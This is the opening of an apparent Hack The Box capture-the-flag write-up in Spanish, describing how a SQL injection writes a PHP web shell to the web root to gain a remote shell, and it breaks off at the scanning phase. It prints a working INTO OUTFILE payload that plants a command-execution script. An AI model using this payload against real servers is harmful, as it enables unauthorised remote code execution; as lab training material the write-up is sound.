
---
 - Tags: #SQLi #HTB #Easy #web #php
--- 

#### QUÉ SE EXPLOTA:

Es una maquina donde vamos a explotar una inyección SQL y a través de ella estaremos ganando acceso al sistema mediante la inclusión de un archivo .php. Esta inclusión la vamos a realizar a través de la inyección SQL.

```bash
and select "<?php system($_REQUEST['cmd']); ?>" into outfile "/var/www/html/script.php"
```

A través del payload anterior podríamos crear el archivo script.php en /var/www/html. 
Ese script php será mediante el cual ganaremos una shell remota. 

#### Write UP
##### Primer Fase: ESCANEOS

Lo primero que tenemos que hacer es escanear

